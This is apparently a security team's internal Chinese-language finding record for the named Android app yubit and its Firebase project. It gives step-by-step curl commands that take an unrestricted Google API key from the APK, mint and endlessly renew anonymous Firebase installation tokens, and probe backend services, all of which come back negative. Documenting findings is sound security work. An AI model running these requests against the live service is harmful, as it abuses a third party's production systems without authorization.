# yubit APK 内置 Google API Key 未配「Android 应用」限制 → 匿名签发 Firebase 安装身份（safex-prod）

> 方法与通用判据见 KB「google-api-key-unrestricted-anon-firebase-installation-ident」（id 8586）。
> 本条只记录 **本目标的专属四件套 + 实测结果 + 阴性边界**，下次打同一品牌直接复用，不必重跑数据面探针。
> 正文中 API Key / refreshToken / authToken / fid 一律脱敏；复现时按第 1 节从 APK 现场提取。

## 0. 前置

- 目标 APK 公开可下：`https://cdn.staticyb.com/static/app/files/yubit/mainnet/yubit.apk`（包名 `app.safex.vip`，v5.20.1）
- 出网可达 `*.googleapis.com`；**不需要** Google 账号 / Cookie / OAuth
- 本机有代理：curl 加 `--noproxy '*'`，python requests 用 `trust_env=False`（否则拿到代理页会假阳性/假阴性）

## 1. 从 APK 取四件套（零账号）

```bash
# ① Google API Key
python -c "import re;print(set(re.findall(rb'AIza[0-9A-Za-z_-]{35}',open('yubit.apk','rb').read())))"
# ② 一次捞全（resources.arsc 是二进制，按 ASCII 串打）
strings -a yubit.apk | grep -Eo '(AIza[0-9A-Za-z_-]{35}|1:[0-9]{12,13}:android:[0-9a-f]{16,24}|[a-z0-9-]+\.firebasestorage\.app)' | sort -u
# ③ 包名 / 版本
aapt dump badging yubit.apk | head -1
# ④ 签名证书 SHA-1（只在 key 配了应用限制时才需要，本目标不需要）
apksigner verify --print-certs yubit.apk | grep -i sha-1
```

本目标取值：

| 字段 | 值 |
|---|---|
| google_api_key | `AIzaSy…OrfH4`（39 字符，见 `<REDACTED>`；从 resources.arsc / libapp.so 提取） |
| project_number | `4416550485` |
| project_id | `safex-prod` |
| mobilesdk_app_id | `1:4416550485:android:9bb28dccc86374304b86dc` |
| storage_bucket | `safex-prod.firebasestorage.app` |
| 包名 / 版本 | `app.safex.vip` / 5.20.1 |
| 签名 SHA-1 | `64:B6:56:2D:6D:04:2A:76:9F:52:1A:C4:03:2C:70:B6:42:59:42:44` |

## 2. 一发判形态：key 有没有配「Android 应用」限制

```bash
KEY=<从 APK 提取>
curl -sS --noproxy '*' -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/4416550485/namespaces/firebase:fetch?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"appInstanceId":"probe-0x1","appId":"1:4416550485:android:9bb28dccc86374304b86dc"}'
# 200 {"state":"NO_TEMPLATE"}  -> key 有效且未配应用限制（NO_TEMPLATE 属业务无模板，不算失败）
# 403 API_KEY_ANDROID_APP_BLOCKED -> 配了限制，改走「包名 + 签名 SHA-1 补 X-Android-* 头」路径
```

## 3. 主链：匿名签发 + 无限续期（写操作，用一次性 fid）

```bash
FID=$(openssl rand -hex 8)
curl -sS --noproxy '*' -X POST \
  "https://firebaseinstallations.googleapis.com/v1/projects/4416550485/installations?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"appId\":\"1:4416550485:android:9bb28dccc86374304b86dc\",\"authVersion\":\"FIS_v2\",\"fid\":\"$FID\",\"sdkVersion\":\"a:17.0.0\"}"
# 期望 200:
# {"name":"projects/4416550485/installations/<FID>","fid":"<FID>",
#  "refreshToken":"<REDACTED>",
#  "authToken":{"token":"<JWT alg=ES256, payload.projectNumber=4416550485>","expiresIn":"604800s"}}

# 续期（可无限次）
RT=<上一步 refreshToken>
curl -sS --noproxy '*' -X POST \
  "https://firebaseinstallations.googleapis.com/v1/projects/4416550485/installations/$FID/authTokens:generate?key=$KEY" \
  -H "Authorization: FIS_v2 $RT" -H 'Content-Type: application/json' -d '{}'
# 期望 200 {"token":"<JWT>","expiresIn":"604800s"}
```

判据：
1. 不带任何 `X-Android-Package` / `X-Android-Cert` 仍 200 → key 未配「Android 应用」限制（核心结论）。
2. refreshToken 能续期 → 从"临时 200"升级为"可持续的项目级身份"。

## 4. 项目配置读取（同一 key，零凭据）

```bash
curl -sS --noproxy '*' "https://identitytoolkit.googleapis.com/v1/projects?key=$KEY"
# 200 {"projectId":"4416550485","authorizedDomains":["localhost","safex-prod.firebaseapp.com","safex-prod.web.app"]}
```

## 5. 影响边界（本目标实测，逐面记录，全部阴性）

| 面 | 请求 | 实测结果 | 结论 |
|---|---|---|---|
| Firestore | `GET https://firestore.googleapis.com/v1/projects/4416550485/databases/(default)/documents/users?key=$KEY` | `403 SERVICE_DISABLED` | 服务未开通（不是 rules 拒绝） |
| RTDB | `GET https://safex-prod.firebaseio.com/.json?shallow=true`、`safex-prod-default-rtdb…` | `404` | 库不存在/未启用 |
| Storage | `GET https://firebasestorage.googleapis.com/v0/b/safex-prod.firebasestorage.app/o?maxResults=5&key=$KEY` | `404 "The specified bucket does not exist."` | 桶不存在 |
| Hosting | `GET https://safex-prod.firebaseapp.com/__/firebase/init.json`、`safex-prod.web.app/…` | `404 "Site Not Found"` | 无站点 |
| Remote Config | `…/namespaces/firebase:fetch` | `200 {"state":"NO_TEMPLATE"}` | 链路可用，无配置下发 |
| Auth provider | `POST identitytoolkit /v1/accounts:createAuthUri` providerId=password | `400 OPERATION_NOT_ALLOWED` | Email/Password 未启用 |
| 匿名 Auth | `POST …/v1/accounts:signUp` | `ADMIN_ONLY_OPERATION` | 匿名注册被禁 |
| 账号枚举 | `signInWithPassword` 随机邮箱 | `INVALID_LOGIN_CREDENTIALS`（无差异） | 无枚举面 |
| API 白名单对照 | `POST translation.googleapis.com/language/translate/v2?key=$KEY` | `403 API_KEY_SERVICE_BLOCKED` | **配了 API 服务白名单，但没配 Android 应用限制** |

结论：仅证明「客户端凭据可被任意第三方滥用、可匿名铸造并续期安装身份、项目元信息暴露」，**未取得用户/资金数据**，定 low。

## 6. 判据与常见误判

1. `NO_TEMPLATE` 不是失败，200 就说明 key 有效未受限。
2. `API_KEY_SERVICE_BLOCKED` 说明 API 白名单生效，不是 key 失效；同时读它的错误文案可判断"应用限制"这一维度是否为空。
3. `SERVICE_DISABLED` / `has not been used in project` = 服务没开通，不是 rules 拒绝，换集合/路径无意义。
4. FCM v1 `API keys are not supported by this API` 是协议层限制（只收 OAuth2），不要当成 key 被禁。
5. 别循环 POST installations：会污染生产项目安装记录并吃配额，用一次性 fid。
6. 报告口径：不可写成"可读用户数据"；必须把第 5 节的阴性面写进去。

## 7. 溯源

task#10 / finding_id=330，2026-11-18 15:47–15:50 UTC，ARTEX Linux 执行机 curl 8.18 直连 `*.googleapis.com`；
原始响应：`/opt/artex/data/tasks/10/i7418/{fi.json,fi_refresh.json,fi_recheck.json,it_get.json,tr.json,fs_users.json,rtdb1.txt,rtdb2.txt,st_json.json,h1.json,rc.json}`；
APK 静态提取：`/opt/artex/data/tasks/10/i6633/{yubit.apk,x/.../resources.arsc,x/lib/arm64-v8a/libapp.so}`。